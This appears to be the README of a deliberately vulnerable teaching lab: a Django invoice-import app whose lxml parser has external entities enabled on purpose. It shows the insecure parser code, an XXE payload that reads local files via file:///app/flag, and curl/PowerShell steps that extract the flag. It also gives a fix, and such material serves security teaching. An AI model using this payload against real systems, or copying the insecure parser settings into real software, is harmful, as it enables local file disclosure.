# 电子发票导入 XXE（Python · Django · lxml · Gunicorn）

> CNS-A 题强化版 · 组员1 靶场场景 #10 · `xxe-python-django`
>
> **教学靶场声明**：本场景的应用**故意存在 XML 外部实体注入（XXE，CWE-611）漏洞**。服务端使用 lxml 解析用户提交的发票 XML 时显式开启外部实体与 DTD 解析，攻击者可读取应用进程可读的本地文件（包括 `/app/flag`）并让内容回显在发票预览页。仅用于本地隔离环境中的网络安全教学与演练，**禁止部署到公网或任何生产环境**。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `xxe-python-django` |
| 漏洞类别 | XML 外部实体注入（XML External Entity Injection，XXE），**CWE-611**；`meta.json` 标记为 **A02:2025** |
| 技术栈 | Python **3.12.16** · Django **5.2.20 LTS** · lxml **6.2.1**（内置 libxml2 **2.14.6**）· Gunicorn **27.0.1**（gthread）· WhiteNoise **6.12.0** |
| 难度 | ★★（medium） |
| 应用端口 | 容器内 `8000`；compose 默认 `HOST_PORT=8000`，本次验证使用 `HOST_PORT=18010` |
| 容器形态 | **单容器**，统一入口 `docker-compose.yml`，服务名 `app`，镜像 `cns-range/xxe-python-django:latest` |
| Compose 项目 | 验证项目 `cns-xxe`；容器 `cns-xxe-app-1` |
| 内存 / CPU 限制 | `512m` / `1.0`，`pids_limit: 256`，非 root 运行（uid/gid `10001(invoiceflow)`） |
| flag 位置 | 容器内 `/app/flag`（权限 `400`，属主 `invoiceflow`，不在 `/app/staticfiles` 或任何 Web 可服务目录）；入口脚本从环境变量 `FLAG` 写入，未注入时回退镜像内开发默认值 |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | `POST /invoices/import/` 使用 lxml `XMLParser(resolve_entities=True, load_dtd=True, ...)` 解析用户 XML；`<!ENTITY xxe SYSTEM "file:///app/flag">` 被展开到发票字段并在页面回显 |
| 修复对照 | 禁用实体与 DTD（`resolve_entities=False, load_dtd=False`）、拒绝 `DOCTYPE/ENTITY`、使用模式校验/白名单，并将 Flag/校验移出不可信 XML 解析所在信任域 |

### 界面风格

应用是虚构的内部 **「票流 · 电子发票工作台」**：浅蓝白背景、白色圆角卡片、蓝色主按钮，中文业务界面。用户可以直接编辑预填的 XML 发票报文，也可以上传本地 `.xml` 文件；提交后页面展示发票抬头、发票号码、开票日期、购买方、销售方、商品明细、不含税金额、税额和价税合计。表单同时支持文本与文件，**同时提供时以文件为准**。

首页只展示业务内容与一张可解析的示例发票。页面**不显示**题面、难度、分值、Hint、Flag 提交表单、`CWE/OWASP` 标签、`/verify` 入口或任何「XXE / 外部实体 / 漏洞」提示。题面、Hint 与「提交 Flag」由 `fd` 平台承载；平台提交时转发到实例 `POST /verify`。

![票流电子发票导入首页](docs/evidence/01-invoice-import-home.png)

正常解析示例发票后的完整页面（由 Edge 无头浏览器真实填写表单并渲染）：

![发票预览页面](docs/evidence/02-invoice-preview.png)

本场景的自动化证据为 [`smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)、[`runtime-checks.txt`](docs/evidence/runtime-checks.txt)、[`browser-checks.txt`](docs/evidence/browser-checks.txt) 与 [`verification-report.md`](docs/evidence/verification-report.md)。

---

## 二、交付物清单

目录按最新《调度需求文档》的约定命名为 `challenges/xxe-python-django/`，与 `meta.json` 的 `id` 一致。`meta.json` **保持原样**：`id`、`category`、`owasp` 未改动，现有 `hint` 已与本场景一致（外部实体读取服务器文件），无需修改；CWE-611 记录在本文档与验证报告中。

```
challenges/xxe-python-django/
├── Dockerfile                       # python:3.12-slim + 锁定依赖 + 非 root 运行
├── docker-compose.yml               # 统一调度入口（服务名 app、FLAG 注入、512m 限制）
├── .dockerignore
├── .gitignore
├── meta.json                        # 场景元数据（保留原内容）
├── flag.txt                         # 开发默认 Flag（生产由调度器通过 FLAG 覆盖）
├── README.md                        # 本文档
├── docker/
│   └── entrypoint.sh                # 写入 /app/flag → 清理回退文件与环境变量 → 启动 Gunicorn
├── src/                             # Django 工程（容器内工作目录 /app）
│   ├── manage.py
│   ├── requirements.txt             # 全部运行依赖锁定到具体版本
│   ├── invoiceflow/
│   │   ├── __init__.py
│   │   ├── settings.py              # Django 5.2 LTS 配置（DEBUG=False，无数据库/会话）
│   │   ├── urls.py
│   │   └── wsgi.py
│   └── billing/
│       ├── __init__.py
│       ├── apps.py
│       ├── flag.py                  # 读取 /app/flag + hmac.compare_digest
│       ├── xml_import.py            # 故意不安全的 lxml 解析配置与发票字段映射
│       ├── views.py                 # 首页、导入、healthz、verify
│       ├── samples/invoice.xml      # 正常示例发票（首页预填）
│       ├── templates/billing/index.html
│       └── static/billing/
│           ├── style.css            # 浅色业务界面样式
│           └── favicon.svg
├── exploit/
│   └── xxe-payload.xml              # 手工复现用 XXE 报文（不进入镜像）
├── scripts/
│   └── smoke_test.py                # 仅标准库的端到端冒烟测试（40 项断言）
└── docs/evidence/
    ├── 01-invoice-import-home.png
    ├── 02-invoice-preview.png
    ├── smoke-test-output.txt        # 主实例最终运行输出（40/40）
    ├── smoke-test-output-custom-flag.txt  # 自定义 Flag 实例 B 输出（40/40）
    ├── build-output.txt             # 无缓存构建原始日志
    ├── runtime-checks.txt           # 版本、权限、资源、日志与 HTTP 核验原始记录
    ├── browser-checks.txt           # Edge 真实表单提交与 CSS 计算样式记录
    └── verification-report.md       # 完整验证报告
```

`meta.json` 关键字段（完整内容见文件，未改动）：

```json
{
  "id": "xxe-python-django",
  "name": "XXE（Python/Django）",
  "category": "XXE",
  "owasp": "A02:2025",
  "techStack": {"language": "Python", "framework": "Django", "server": "Gunicorn"},
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 8000,
  "memoryLimit": "512m",
  "flagType": "env",
  "verifyPath": "/verify",
  "difficulty": "medium",
  "hint": "接口会解析上传的 XML，尝试通过外部实体读取服务器上的文件。",
  "timeoutMinutes": 30
}
```

锁定依赖（`src/requirements.txt`，与容器内 `pip freeze` 一致）：

```text
Django==5.2.20
gunicorn==27.0.1
lxml==6.2.1
whitenoise==6.12.0
asgiref==3.14.0
sqlparse==0.6.1
```

---

## 三、架构与启动流程

```
┌──────────────────── 单个 Docker 容器 cns-xxe-app-1（非 root 10001，mem 512m，cpus 1.0）────────────────────┐
│  0.0.0.0:8000  Gunicorn 27.0.1（gthread，2 workers × 2 threads）                                          │
│           │                                                                                              │
│           ▼                                                                                              │
│   Django 5.2.20 LTS + lxml 6.2.1 / libxml2 2.14.6 + WhiteNoise 6.12.0                                     │
│     ├─ GET  /                  票流电子发票导入首页（可编辑 XML / 上传 XML）                                 │
│     ├─ POST /invoices/import/  lxml 解析（故意开启外部实体与 DTD）→ 票面预览                                 │
│     ├─ GET  /healthz           {"status":"UP","app":"InvoiceFlow"}                                       │
│     └─ POST /verify            hmac.compare_digest(输入, /app/flag) → 布尔值                              │
│                                                                                                          │
│  /app/flag                     运行时 Flag（0400，属主 invoiceflow，不在静态目录）                          │
│  /app/private/flag.txt         镜像内置开发回退（0400；入口启动后删除）                                     │
│  /app/staticfiles/             WhiteNoise 提供（仅 style.css 与 favicon.svg）                             │
│  /app 其余源码                  root 只读；无数据库、无会话、无持久化卷                                    │
└──────────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

### 3.1 容器启动顺序（`docker/entrypoint.sh`）

1. 读取环境变量 `FLAG`；若为空，回退到已有的 `/app/flag`（同一容器重启场景），再回退到镜像内的 `/app/private/flag.txt`（开发默认值）。只去掉首尾 CR/LF，**不打印内容**。
2. 以应用用户清理旧权限并写入 `/app/flag`：先 `chmod 600`、以 `umask 077` 写入、再 `chmod 400`。`/app/flag` 预先归 `invoiceflow` 所有，因此非 root 入口脚本可以在容器重启时重复写入；`/app` 代码目录保持 root 只读。
3. `unset FLAG FLAG_VALUE`，并删除 `/app/private/flag.txt`，随后 `exec gunicorn invoiceflow.wsgi:application --bind 0.0.0.0:8000 --workers 2 --threads 2 --timeout 30 --graceful-timeout 10 --access-logfile - --error-logfile -`。运行中的 Gunicorn PID 1 环境里没有 `FLAG`。

镜像内**没有** `/app/flag.txt`；开发回退文件位于 `/app/private/flag.txt`（目录 `0700`、文件 `0400`，仅应用用户可访问），入口执行后会删除，归档检查显示回退文件数为 `0`。

### 3.2 镜像构建要点（`Dockerfile`）

- 基础镜像 `python:3.12-slim`（构建时解析为 `python:3.12-slim@sha256:df5f432ededef71dda688441d1e57f631b2427541ac6cce5cf65da41745d3f76`），容器内 Python **3.12.16**。
- `pip install` 使用 `src/requirements.txt` 的全量锁定版本（6 个包），带 5 次重试；`lxml==6.2.1` 使用 manylinux wheel，无需在镜像内编译。
- 构建期运行 `collectstatic`，收集 `billing/static/` 下的 `style.css`、`favicon.svg` 共 **2** 个静态文件到 `/app/staticfiles`，并 `chmod -R a+rX`。
- 创建系统用户 `invoiceflow`（uid/gid `10001`，无登录 shell）；`/home/invoiceflow`、`/app/private`、`/app/flag` 归 `invoiceflow`，其余 `/app` 源码、模板、静态文件保持 root 只读。
- 不复制 `docs/`、`scripts/`、`exploit/`、`README.md` 等非运行文件（见 `.dockerignore`）；`flag.txt` 仅作为开发回退复制到 `/app/private/flag.txt`。
- Dockerfile 未使用 `# syntax=` 指令，避免额外的 Docker Hub 前端镜像拉取依赖。

### 3.3 业务处理与输入约束

1. **首页**：预填 `src/billing/samples/invoice.xml`；提供 XML 编辑框与文件选择框，表单 `POST /invoices/import/`（`enctype="multipart/form-data"`）。表单带 CSRF Token。
2. **导入**：文件优先于编辑框。领取文件时最多读取 `256 KB + 1` 字节；文本按 UTF-8 计算字节数；超限返回 `413` 与中文提示。空表单、空文件、空 XML 同样返回友好错误。
3. **解析**：调用 `xml_import.parse_invoice(raw)`，根节点必须是 `<invoice>`；字段通过固定 XPath 读取并映射为展示模型，不将用户 XML 交给模板引擎执行。金额使用 `Decimal` 格式化（如 `¥8,988.80`），异常金额保留原文并由模板转义；明细最多展示前 50 项并提示总数。
4. **展示**：成功时在同一响应渲染预览页，来源标记为「示例报文 / 在线编辑 / 上传文件 · 文件名」；上传文件同时回填编辑框（非 UTF-8 时保留示例文本）。失败时保留编辑内容并显示中文错误，不返回 traceback 或解析器细节。
5. **不保存**：无上传落盘、无数据库、无会话、无历史记录；每次请求独立处理。响应带 `Cache-Control: no-store`。

`DATA_UPLOAD_MAX_MEMORY_SIZE=2 MB`、`FILE_UPLOAD_MAX_MEMORY_SIZE=2 MB` 作为 Django 层保护，业务 XML 上限为 `256 KB`；`DATA_UPLOAD_MAX_NUMBER_FIELDS=32`。

### 3.4 CSRF 与无状态设计

- 首页表单使用 Django CSRF Token（Cookie + 隐藏字段）；`CsrfViewMiddleware` 保持启用。`POST /invoices/import/` 未携带有效 Token 返回 `403`，冒烟测试已覆盖。
- 无状态的 JSON 校验端点 `POST /verify` 使用 `@csrf_exempt`，便于 `fd` 平台与标准库脚本直接调用；它只返回布尔值，不读取/回显提交的 Flag 以外的数据，也不存在会话。
- 无登录、无账号、无管理后台、无数据库；这是本地单用户教学靶场，请由调度器按用户分配独立实例。

---

## 四、快速开始

在场景目录 `challenges/xxe-python-django/` 下执行（Windows PowerShell；Windows PowerShell 中请用 `curl.exe`，不要用别名 `curl`）：

```powershell
cd 'C:\Users\吴江涛\Documents\Web安全靶场-题目A\challenges\xxe-python-django'

# 构建并启动（默认宿主端口 8000；本次验证使用 18010）
$env:HOST_PORT = '18010'
docker compose -p cns-xxe up -d --build

# 查看状态与日志
docker compose -p cns-xxe ps
docker compose -p cns-xxe logs -f app

# 浏览器访问
# http://127.0.0.1:18010

# 健康检查
curl.exe -sS http://127.0.0.1:18010/healthz
# {"status": "UP", "app": "InvoiceFlow"}

# 自动冒烟测试（仅标准库）
python scripts\smoke_test.py --base-url http://127.0.0.1:18010 --expected-flag "flag{dev_xxe_python_django_2026}"

# 停止并销毁实例（无持久化卷）
docker compose -p cns-xxe down
Remove-Item Env:HOST_PORT
```

Bash（Git Bash / WSL / Linux）等价命令：`HOST_PORT=18010 docker compose -p cns-xxe up -d --build`、`docker compose -p cns-xxe ps`、`HOST_PORT=18010 docker compose -p cns-xxe down`。

本次交付实际使用的镜像为 `cns-range/xxe-python-django:latest`（基于 `python:3.12-slim`，镜像 ID `05eeb9666b98`，约 **261MB**），容器为 `cns-xxe-app-1`，宿主端口 **18010**。最终验证前使用 `docker compose -p cns-xxe build --no-cache` 从零重建；原始日志见 [`build-output.txt`](docs/evidence/build-output.txt)。

### 4.1 注入自定义 Flag（调度器等价操作）

```powershell
$env:FLAG = 'flag{my-unique-invoice-flag}'
$env:HOST_PORT = '18021'          # 可选：多实例时改宿主端口
docker compose -p my-invoice-xxe up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
FLAG='flag{my-unique-invoice-flag}' HOST_PORT=18021 docker compose -p my-invoice-xxe up -d --build
```

入口脚本以 `FLAG` 为准，将实例自己的值写入 `/app/flag`。未传 `FLAG` 时，compose 默认值与仓库 `flag.txt` 一致：`flag{dev_xxe_python_django_2026}`。已使用独立实例 B（项目 `cns-xxe-flagcheck`、端口 `18020`、`FLAG=flag{custom_xxe_instance_b_7e4c1a}`）完成双实例交叉校验；详见验证报告。

### 4.2 给调度器的对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | compose service `app`；镜像 `cns-range/xxe-python-django:latest` |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | compose **未设置** `container_name`，不同 `-p` 项目名可并发启动；已实测主实例 A（18010）与验证实例 B（18020）并存 |
| Flag 注入 | 环境变量 `FLAG=<唯一值>`（`meta.flagType=env`）；入口写入 `/app/flag`，并从运行进程环境移除 |
| 端口 | 容器内 `8000`；`HOST_PORT` 覆盖宿主端口（默认 8000，`HOST_PORT=0` 可由 Docker 随机分配）；最终以 `meta.appPort` 为准 |
| 通关校验 | `POST /verify`，`Content-Type: application/json`，`{"flag":"提交值"}` → `{"passed":true|false}` |
| 健康检查 | `GET /healthz` → 200 `{"status":"UP","app":"InvoiceFlow"}`；compose 已内置 healthcheck（容器内 Python urllib，每 5 秒） |
| 资源限制 | compose 已设置 `mem_limit: 512m`、`cpus: 1.0`、`pids_limit: 256`、`user: "10001:10001"`、`security_opt: no-new-privileges:true`、`restart: "no"` |
| 数据生命周期 | 无数据库、无上传持久化、无卷；`down` 后无业务数据；`restart` 保留容器可写层并重新执行入口脚本 |
| 重启 | 同一容器 `docker compose restart` 会重新执行入口脚本，按当前容器环境中的 `FLAG` 重写 `/app/flag`；已实测 A、B 重启后仍 healthy，A 40/40，B 仍接受自定义 Flag |
| 安全边界 | 必须按用户独立实例运行；容器内 XXE 可读取应用权限下的本地文件，禁止对外暴露 |

> 说明：镜像构建首次需要访问 Docker Hub 拉取 `python:3.12-slim` 并通过 pip 从 PyPI 下载锁定依赖；正常运行时不需要外部网络。compose 中 `FLAG` 的默认值仅用于本地开发，生产调度必须显式注入唯一值。

---

## 五、接口契约

| 方法 | 路径 | 请求 | 响应与说明 |
|---|---|---|---|
| GET | `/` | — | `200 text/html`，中文「票流 · 电子发票导入」页面；预填正常示例 XML；无题面/Hint/Flag 表单/`/verify` 入口 |
| POST | `/invoices/import/` | `multipart/form-data`：`csrfmiddlewaretoken` + `xml_text`（UTF-8 文本）或 `invoice_file`（XML 文件）；同时提供时文件优先 | 成功 `200 text/html`，同一页面渲染票面预览；XML 语法错误/根节点错误/空输入 `400`；超 256 KB `413`；缺少/无效 CSRF Token `403` |
| GET | `/healthz` | — | `200 application/json`：`{"status": "UP", "app": "InvoiceFlow"}`；不读取 Flag，不泄露内部路径/版本 |
| POST | `/verify` | JSON `{"flag":"..."}` | `200 {"passed": true|false}`；缺失、空字符串、仅空白、非字符串、错误值、畸形 JSON 均返回 `false`；正确值返回 `true`；非 POST 返回 `405 {"passed":false}`；Flag 文件不可用时返回 `503 {"passed":false}` |

除 `/verify` 外，状态变更页面表单依赖 Django CSRF 校验；浏览器自动携带 Token 与 Cookie，命令行需先获取 Token（见第七节）。`/verify` 不返回期望值、不回显异常细节。

### 5.1 正常示例 XML

首页预填的示例来自 `src/billing/samples/invoice.xml`，并已通过真实提交解析测试：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<invoice>
  <header>
    <title>电子发票（增值税专用发票）</title>
    <invoiceNumber>FP-2026-0018</invoiceNumber>
    <issueDate>2026-12-18</issueDate>
    <seller>云杉科技（上海）有限公司</seller>
    <sellerTaxId>91310000MA1X8K2P7Q</sellerTaxId>
  </header>
  <buyer>
    <name>青禾设计工作室</name>
    <taxId>91310105MA1F4T9L2C</taxId>
    <address>上海市长宁区虹桥路 188 号</address>
  </buyer>
  <lineItems>
    <item>
      <name>云存储服务（年度）</name>
      <specification>100GB</specification>
      <quantity>1</quantity>
      <unit>项</unit>
      <unitPrice>6000.00</unitPrice>
      <amount>6000.00</amount>
    </item>
    <item>
      <name>技术支持服务</name>
      <specification>标准版</specification>
      <quantity>1</quantity>
      <unit>项</unit>
      <unitPrice>2480.00</unitPrice>
      <amount>2480.00</amount>
    </item>
  </lineItems>
  <summary>
    <amountExcludingTax>8480.00</amountExcludingTax>
    <taxAmount>508.80</taxAmount>
    <totalAmount>8988.80</totalAmount>
    <currency>CNY</currency>
  </summary>
</invoice>
```

解析后的典型展示值为：发票抬头「电子发票（增值税专用发票）」、发票号码 `FP-2026-0018`、开票日期 `2026-12-18`、购买方「青禾设计工作室」、销售方「云杉科技（上海）有限公司」、2 条明细、不含税金额 `¥8,480.00`、税额 `¥508.80`、价税合计 `¥8,988.80`。

### 5.2 字段映射与容错

| XML 路径（相对 `<invoice>`） | 页面字段 |
|---|---|
| `header/title` | 发票抬头 |
| `header/invoiceNumber`、`header/issueDate` | 发票号码、开票日期 |
| `header/seller`、`header/sellerTaxId` | 销售方名称、销售方纳税人识别号 |
| `buyer/name`、`buyer/taxId`、`buyer/address` | 购买方名称、税号、地址 |
| `lineItems/item/{name,specification,quantity,unit,unitPrice,amount}` | 商品及服务明细 |
| `summary/{amountExcludingTax,taxAmount,totalAmount,currency}` | 不含税金额、税额、价税合计、币种 |

- 根节点必须是 `<invoice>`；缺省字段用 `未提供` / `未填写` / `未命名发票` 等占位，不会触发 500。
- 金额由 `Decimal` 格式化并附币种符号（`CNY → ¥`）；无法解析或过于极端的数值保留原文（Django 自动转义）。
- 最多展示前 50 条明细；更多时显示总数与截断提示。
- 文件优先于编辑框；错误页保留当前编辑内容供修正。非 UTF-8 上传文件解析成功后，编辑框保留示例文本，但结果来自上传文件。

### 5.3 `/verify` 示例

```powershell
$base = 'http://127.0.0.1:18010'

$wrong = @{ flag = 'wrong' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $wrong -UseBasicParsing).Content
# {"passed": false}

$right = @{ flag = 'flag{dev_xxe_python_django_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri "$base/verify" -ContentType 'application/json' -Body $right -UseBasicParsing).Content
# {"passed": true}
```

```bash
curl -sS -X POST http://127.0.0.1:18010/verify -H 'Content-Type: application/json' \
  -d '{"flag":"flag{dev_xxe_python_django_2026}"}'
# {"passed": true}
```

`src/billing/flag.py` 每次读取 `/app/flag`，去除候选值与期望值首尾空白后用 `hmac.compare_digest` 比较 UTF-8 字节；非字符串/空值直接返回 `False`，不会返回或记录期望值。

### 5.4 HTML 转义与模板安全

- 全部动态值通过 Django 模板自动转义输出，模板中没有 `|safe` / `mark_safe`；未将用户 XML 送入 Django 模板引擎求值，也未使用 `eval`、`exec`、`subprocess` 或动态模板拼接。
- 已实测：发票抬头解析为 `电子发票<script>alert('invoice')</script>{{ 7*7 }}` 时，响应中只出现转义后的 `&lt;script&gt;`，原始脚本标签不出现，`{{ 7*7 }}` 保持字面量（无 SSTI）。
- 测试脚本构造 XXE 的 `&xxe;` 引用不会破坏模板转义；外部文件内容回显到发票抬头和购方名称时同样经过模板自动转义（本场景默认 Flag 仅含安全字符）。

---

## 六、漏洞说明

### 6.1 业务数据流

「票流 · 电子发票工作台」面向财务场景：用户把供应商发来的 XML 发票报文粘贴到编辑框，或直接上传 `.xml` 文件；服务端解析后展示票面信息，便于核对抬头、交易双方、明细和金额。XML 适合承载结构化发票字段，但**发票报文来自外部、不可信**；实现却选择了允许 DTD 与外部实体的 lxml 解析配置，并在展示字段中直接使用解析结果。

### 6.2 故意漏洞代码

位置：`src/billing/xml_import.py`。

```python
def _parse_document(raw: bytes) -> etree._Element:
    """故意不安全的解析器配置（见模块说明）。"""
    parser = etree.XMLParser(
        resolve_entities=True,   # 解析并展开实体（包含外部实体）
        load_dtd=True,           # 加载 DTD，使内部/外部 DTD 声明生效
        dtd_validation=False,    # 不要求文档提供 DTD 校验
        no_network=True,         # 禁止网络加载，保留 file:// 本地实体
        huge_tree=False,         # 关闭超大文档模式
    )
    return etree.fromstring(raw, parser=parser)
```

解析后，`parse_invoice()` 使用固定 XPath 读取字段：

```python
title=_fallback(_string(root, "string(./header/title)"), "未命名发票"),
buyer_name=_fallback(_string(root, "string(./buyer/name)"), "未填写"),
```

页面模板直接输出 `{{ invoice.title }}` 与 `{{ invoice.buyer_name }}`。因此，只要实体在这些元素中被引用，`/app/flag` 的内容就会进入预览页。**解析器配置和把不可信 XML 与 Flag/业务页面放在同一信任域，是本场景故意保留的漏洞链。**

### 6.3 为什么要显式开启解析器参数

本场景实测锁定版本：**lxml 6.2.1，内置 libxml2 2.14.6**（`etree.LIBXML_VERSION == etree.LIBXML_COMPILED_VERSION == (2, 14, 6)`）。在同一镜像内对同一份带内部 DTD 实体引用的 XML 做对比：

| 解析器配置 | 实测结果 |
|---|---|
| lxml 默认 `etree.XMLParser()` | `XMLSyntaxError: Entity 'xxe' not defined`；默认不加载该 DTD/实体，XXE 不会成功 |
| `resolve_entities=True, load_dtd=True, dtd_validation=False, no_network=True, huge_tree=False` | 成功解析，`header/title` 得到 `/app/flag` 的完整内容（32 字符默认 Flag） |
| `resolve_entities=False, load_dtd=False, no_network=True` | 实体不被展开，标题为空（安全对照） |

`no_network=True` 会阻止网络加载/SSRF，**不会阻止 `file://` 本地实体**；因此 `file:///app/flag` 仍可读取。也就是说，该漏洞不是“lxml 默认就这样”，而是本场景在解析用户 XML 时**显式启用**了 `resolve_entities=True` 与 `load_dtd=True`，且未禁止 `DOCTYPE`/实体声明；如果未来升级导致行为变化，应把上面的显式不安全参数视为漏洞的一部分，并在修复时替换为安全配置（见第八节）。构建日志、运行态探针与原始记录见 [`build-output.txt`](docs/evidence/build-output.txt) 与 [`runtime-checks.txt`](docs/evidence/runtime-checks.txt)。

### 6.4 为什么能读取 Flag

- 应用进程以 uid/gid `10001(invoiceflow)` 运行；`/app/flag` 属主为 `invoiceflow`、权限 `0400`，因此应用可读，非 root 权限并不阻止它。
- `/app/flag` 不在 `/app/staticfiles`、模板目录或任何可被 Web 静态路由访问的路径；入口脚本清除了 Gunicorn 进程环境里的 `FLAG`。
- 攻击者只需让 lxml 在解析阶段展开 `<!ENTITY xxe SYSTEM "file:///app/flag">`，并将 `&xxe;` 放入会被渲染的 `<title>` 或 `<buyer><name>`；随后浏览器直接显示 Flag。

### 6.5 Flag 暴露面（正常路径均不可得）

| 路径/渠道 | 实测结果 |
|---|---|
| `GET /` 首页 | 仅业务页面与示例 XML；无 `flag{`、题面、Hint、CWE/OWASP 或 `/verify` 入口 |
| `GET /healthz` | 200 `{"status":"UP","app":"InvoiceFlow"}`；无 Flag |
| `GET /flag`、`GET /app/flag`、`GET /static/flag` | 均 `404`，响应无 Flag |
| `/static/billing/style.css`、`favicon.svg` | 静态目录只有这 2 个文件，权限 644 root；不含 Flag |
| 普通解析/错误响应 | 示例与错误页不含 Flag；错误页不含 traceback、解析器异常类名或内部路径 |
| `/verify` | 只返回 `{"passed": ...}`；不回显期望值 |
| Gunicorn 日志 | 只记录请求行/状态码；全量日志扫描 `flag{...}` 无匹配 |
| 运行进程环境 | `/proc/1/environ` 无 `FLAG=`；入口已 `unset` |
| `/app/private/flag.txt` | 启动后已删除（回退文件计数 0）；`/app/flag.txt` 不存在 |

### 6.6 其他实现选择（不是额外漏洞）

- **CSRF**：首页表单默认校验 Token；这是教学之外的基础防护，不是通关障碍。
- **输入与资源限制**：256 KB XML 上限、`huge_tree=False`、最多展示 50 条明细、`no_network=True`、Gunicorn 30 秒超时；这些只降低误用/DoS 风险，不修复实体解析漏洞。
- **无命令执行**：代码中没有 shell/子进程/动态代码执行；攻击面集中在 XML 解析。
- **`/verify` 豁免 CSRF**：无状态的平台校验接口，只比较 Flag 并返回布尔值，不提供业务状态修改。
- **文件名清理**：上传文件名仅作展示，不参与磁盘路径；原始文件不落盘。

---

## 七、攻击步骤（已实测）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:18010`（或你的实例地址），看到浅色「票流 · 电子发票导入」页面。编辑框已预填正常示例发票；页面没有题面、Hint、Flag 提交框或 `/verify` 链接。
2. 准备下面这份恶意 XML（仓库中同样提供为 [`exploit/xxe-payload.xml`](exploit/xxe-payload.xml)）。它保留正常发票结构，只在内部 DTD 中声明外部实体 `xxe`，并在「发票抬头」`header/title` 与「购买方名称」`buyer/name` 两处引用：

   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE invoice [
     <!ENTITY xxe SYSTEM "file:///app/flag">
   ]>
   <invoice>
     <header>
       <title>&xxe;</title>
       <invoiceNumber>FP-2026-0018</invoiceNumber>
       <issueDate>2026-12-18</issueDate>
       <seller>云杉科技（上海）有限公司</seller>
       <sellerTaxId>91310000MA1X8K2P7Q</sellerTaxId>
     </header>
     <buyer>
       <name>&xxe;</name>
       <taxId>91310105MA1F4T9L2C</taxId>
       <address>上海市长宁区虹桥路 188 号</address>
     </buyer>
     <lineItems>
       <item>
         <name>云存储服务（年度）</name>
         <specification>100GB</specification>
         <quantity>1</quantity>
         <unit>项</unit>
         <unitPrice>6000.00</unitPrice>
         <amount>6000.00</amount>
       </item>
       <item>
         <name>技术支持服务</name>
         <specification>标准版</specification>
         <quantity>1</quantity>
         <unit>项</unit>
         <unitPrice>2480.00</unitPrice>
         <amount>2480.00</amount>
       </item>
     </lineItems>
     <summary>
       <amountExcludingTax>8480.00</amountExcludingTax>
       <taxAmount>508.80</taxAmount>
       <totalAmount>8988.80</totalAmount>
       <currency>CNY</currency>
     </summary>
   </invoice>
   ```

3. 把完整报文粘贴到「发票 XML 报文」编辑框（替换原示例），或选择「或选择 XML 文件」上传 `exploit/xxe-payload.xml`。点击「解析并预览」。浏览器的 CSRF Token 会自动随表单提交。
4. 页面返回「发票预览」，顶部显示「解析成功」。此时：
   - 「发票抬头」正文显示当前实例的 Flag（默认实例为 `flag{dev_xxe_python_django_2026}`）；
   - 「购买方」名称同样显示该 Flag（实体在 `<title>` 与 `<buyer><name>` 两处被展开）；
   - 来源显示为「上传文件 · xxe-payload.xml」或「在线编辑」。
5. 将读到的 Flag 提交到 `fd` 平台（平台转发到实例 `POST /verify`）；本地也可直接调用 `/verify`，返回 `{"passed":true}` 即通关。

> 也可以不整段替换：只新增 `<!DOCTYPE ...>`、在 `<title>` 中放 `&xxe;` 即可复现。完整 payload 只是同时展示两个回显字段并保持文档完整可解析。

### 7.2 命令行复现（PowerShell，已实测）

表单启用了 CSRF，命令行需先保存 Cookie 并从首页提取 Token。以下命令均在场景目录执行（临时文件已由 `.gitignore` 忽略，可删除）：

```powershell
$base = 'http://127.0.0.1:18010'

# 1) 访问首页，保存 CSRF Cookie 并提取隐藏 Token
$page = (& curl.exe -sS -c cookies.txt "$base/") -join "`n"
$token = [regex]::Match($page, 'name="csrfmiddlewaretoken" value="([^"]+)"').Groups[1].Value

# 2) 上传恶意 XML（文件优先于编辑框）
curl.exe -sS -b cookies.txt -o result.html `
  -F "csrfmiddlewaretoken=$token" `
  -F "invoice_file=@exploit/xxe-payload.xml;type=application/xml" `
  "$base/invoices/import/"

# 3) 查看回显字段（HTML 输出中即当前 Flag）
Select-String -Path result.html -Encoding UTF8 `
  -Pattern 'data-field="invoice-title"|data-field="buyer-name"'
```

本次实际运行得到 HTTP `200`（14,496 字节），字段值为：

```text
TITLE=flag{dev_xxe_python_django_2026}
BUYER=flag{dev_xxe_python_django_2026}
```

也可以把 payload 直接放进编辑框字段（不经过文件上传），同样返回 Flag：

```powershell
curl.exe -sS -b cookies.txt -o result-inline.html `
  --data-urlencode "csrfmiddlewaretoken=$token" `
  --data-urlencode "xml_text@exploit/xxe-payload.xml" `
  "$base/invoices/import/"
```

本次实际结果：HTTP `200`，标题字段为 `flag{dev_xxe_python_django_2026}`，来源显示「在线编辑」。Bash / Git Bash 下可用 `curl -c` / `curl -b` 与 `grep -o` 做等价操作；自动化验证直接使用 `smoke_test.py`。

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18010 --expected-flag "flag{dev_xxe_python_django_2026}"
```

仅使用 Python 3 标准库，共 **40 项断言，实测 40/40 通过**，退出码 0，输出见 [`smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)。覆盖分布：

- 健康检查、首页业务界面与预填示例、静态样式/图标、首页敏感文案与初始 Flag 泄露：9 项；
- 无 CSRF Token 的导入请求返回 403：1 项；
- 正常解析：示例文本提交、字段展示、来源标记、HTML 转义、SSTI 字面量、正常 XML 上传、上传字段、文件优先级：8 项；
- 畸形 XML、错误根节点、空输入、超过 256 KB：4 项；
- `/flag`、`/app/flag`、`/static/flag` 直接访问均 404 且无 Flag：1 项；
- XXE：payload 构造、上传解析、抬头回显、购方回显、与运行时 Flag 一致、编辑框粘贴路径：6 项；
- `/verify` 负例（错误/缺失/空/非字符串/null/畸形 JSON）、正例、非 POST：8 项；
